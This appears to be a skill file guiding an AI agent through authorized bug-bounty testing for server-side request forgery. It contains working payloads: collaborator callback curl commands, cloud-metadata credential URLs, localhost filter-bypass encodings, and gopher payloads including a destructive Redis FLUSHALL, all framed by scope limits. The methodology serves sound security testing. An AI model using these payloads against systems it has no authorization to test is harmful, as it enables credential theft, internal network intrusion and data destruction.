---
name: ssrf
description: "Invoke this skill when the task is testing for Server-Side Request Forgery vulnerabilities on an authorized target: parameters that accept URLs or hostnames, webhooks, file fetchers, PDF/image generators, link preview services, import endpoints, and any server-side HTTP client. Covers blind and out-of-band SSRF, internal network discovery, cloud metadata access, and protocol smuggling. Bug bounty and authorized engagement use only."
---

# Server-Side Request Forgery (SSRF)

Under an **authorized** engagement, find parameters where the server fetches a URL you control, then escalate to prove what internal resources or credentials are reachable. The standing finding quality gates and the adversarial gate apply throughout. Proof uses your own collaborator domain as the primary channel — escalation to internal network reads uses the minimum single confirming response.

## Boundaries

| Allowed | Prohibited |
|---|---|
| Confirming SSRF via DNS/HTTP callback to your collaborator | Using confirmed SSRF to interact with internal services beyond one confirming read |
| Reading the cloud metadata endpoint response to prove credential exposure | Using retrieved cloud credentials for any purpose |
| Fetching one internal URL (e.g., `http://localhost/`) to confirm intranet access | Port-scanning the internal network or enumerating internal hosts at scale |
| Demonstrating protocol smuggling (gopher://, dict://) in a lab/staging instance | Sending gopher/dict payloads to internal SMTP, Redis, or database services on production |

## Phase 1: SSRF entry point mapping

Every server-side HTTP client is a candidate:

- [ ] **Explicit URL parameters**: `?url=`, `?src=`, `?dest=`, `?redirect=`, `?uri=`, `?path=`, `?feed=`, `?endpoint=`, `?callback=`, `?load=`, `?fetch=`.
- [ ] **Webhook registration**: endpoints that accept a callback URL and later send a POST to it.
- [ ] **File/media import**: "import from URL", avatar import, PDF/screenshot-from-URL, link preview, favicon fetcher.
- [ ] **Document converters**: HTML-to-PDF, URL-to-image, sitemap fetch.
- [ ] **Integration endpoints**: Slack/Jira/GitHub webhook registration, OAuth callback URL fields in developer settings.
- [ ] **XML/SVG with external entities**: file upload endpoints that parse XML (`<!ENTITY xxe SYSTEM "http://...">`) or SVG with `<image href="http://...">`.
- [ ] **`Host` header injection in password reset**: server fetches the reset link base from the `Host` header.
- [ ] **Redirect chains**: an open redirect followed by a server-side fetch of the final URL.

## Phase 2: blind SSRF confirmation (DNS/HTTP callback first)

For every candidate parameter, send your collaborator URL first. Do not send internal addresses until blind channel is confirmed.

```bash
# interactsh
interactsh-client -server oast.pro &   # starts listener, prints your-id.oast.pro

# Test a GET parameter
curl "https://target.example.com/fetch?url=http://your-id.oast.pro/ssrf-test"

# Test a POST body
curl -X POST https://target.example.com/import \
  -H 'Content-Type: application/json' \
  -d '{"url":"http://your-id.oast.pro/ssrf-test"}'

# Test a webhook registration
curl -X POST https://target.example.com/api/webhooks \
  -H 'Content-Type: application/json' \
  -d '{"event":"push","url":"http://your-id.oast.pro/webhook-test"}'
```

A DNS ping or HTTP request to your collaborator confirms blind SSRF. Record the collaborator log entry as primary evidence.

## Phase 3: internal network and localhost escalation

After blind SSRF is confirmed, escalate with one target per step:

**Step 1 — localhost services:**
```
http://localhost/
http://127.0.0.1/
http://0.0.0.0/
http://[::1]/
http://localhost:8080/
http://localhost:8443/
http://localhost:9200/    (Elasticsearch)
http://localhost:6379/    (Redis — expect binary response)
http://localhost:5432/    (PostgreSQL)
```

**Step 2 — cloud metadata (if cloud-hosted):**
```
http://169.254.169.254/latest/meta-data/                        (AWS IMDSv1)
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://metadata.google.internal/computeMetadata/v1/?recursive=true  (GCP, needs Metadata-Flavor:Google header)
http://169.254.169.254/metadata/instance?api-version=2021-02-01     (Azure, needs Metadata:true header)
```

For AWS, the credential path returns `AccessKeyId`, `SecretAccessKey`, `Token`. Record the full response as evidence. Do not use the credential.

**Step 3 — internal host enumeration (maximum 5 hosts, stop at first response):**

Use private RFC-1918 ranges common in cloud environments: `10.0.0.1`, `10.0.0.2`, `172.16.0.1`, `192.168.1.1`. Record the first responding host and stop — the goal is to prove internal network access, not to map it.

## Phase 4: SSRF filter bypass

If the application blocks obvious SSRF payloads (blocklist of `localhost`, `127.0.0.1`, `169.254.x.x`), attempt:

- [ ] **Alternative localhost representations:**
  ```
  http://127.1/
  http://127.0.1/
  http://2130706433/        (decimal for 127.0.0.1)
  http://0x7f000001/        (hex)
  http://0177.0.0.1/        (octal)
  http://[::ffff:127.0.0.1]/
  http://[0:0:0:0:0:ffff:127.0.0.1]/
  ```
- [ ] **DNS rebinding**: register a domain that resolves to your collaborator IP during validation and 127.0.0.1 during the actual fetch.
- [ ] **Open redirect chain**: `https://target.com/redirect?to=http://169.254.169.254/` — if the server follows redirects from its own domain, blocklist is bypassed.
- [ ] **URL scheme confusion**: `http://localhost\@target.com/` — `@` causes some parsers to treat `localhost` as the host.
- [ ] **IPv6**: `http://[::1]/`, `http://[::ffff:7f00:1]/`.
- [ ] **Short URL**: `http://127.0.0.1.nip.io/` resolves to 127.0.0.1 via public DNS.

## Phase 5: protocol smuggling (lab/staging only)

Only if the program explicitly covers RCE/internal service interaction and you are on a non-production instance:

```
gopher://localhost:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A   (Redis FLUSHALL — destructive, lab only)
dict://localhost:11211/stats                                    (Memcached stats)
gopher://localhost:25/EHLO%20localhost                         (SMTP banner)
```

Never send protocol-smuggling payloads to production targets.

## Tools

| Tool | Use | Notes |
|---|---|---|
| interactsh-client | Blind SSRF DNS/HTTP callback | `interactsh-client -server oast.pro` |
| curl | Payload delivery and response capture | Always available |
| ffuf | SSRF parameter discovery and bypass fuzzing | Available in image |
| nmap (via SSRF) | Internal port discovery — only if program permits active scanning of internal hosts | Maximum 5 hosts, minimum port set |

## Completion self-check

- [ ] Every URL-accepting parameter was tested with a collaborator callback first.
- [ ] Blind SSRF was confirmed via DNS/HTTP ping before attempting internal addresses.
- [ ] Cloud metadata was attempted only after blind confirmation; retrieved credentials were not used.
- [ ] Internal host probing stopped at the first confirming response (≤ 5 hosts).
- [ ] Protocol smuggling payloads were only sent to lab/staging instances.
- [ ] All collaborator logs and response bodies are attached as evidence.
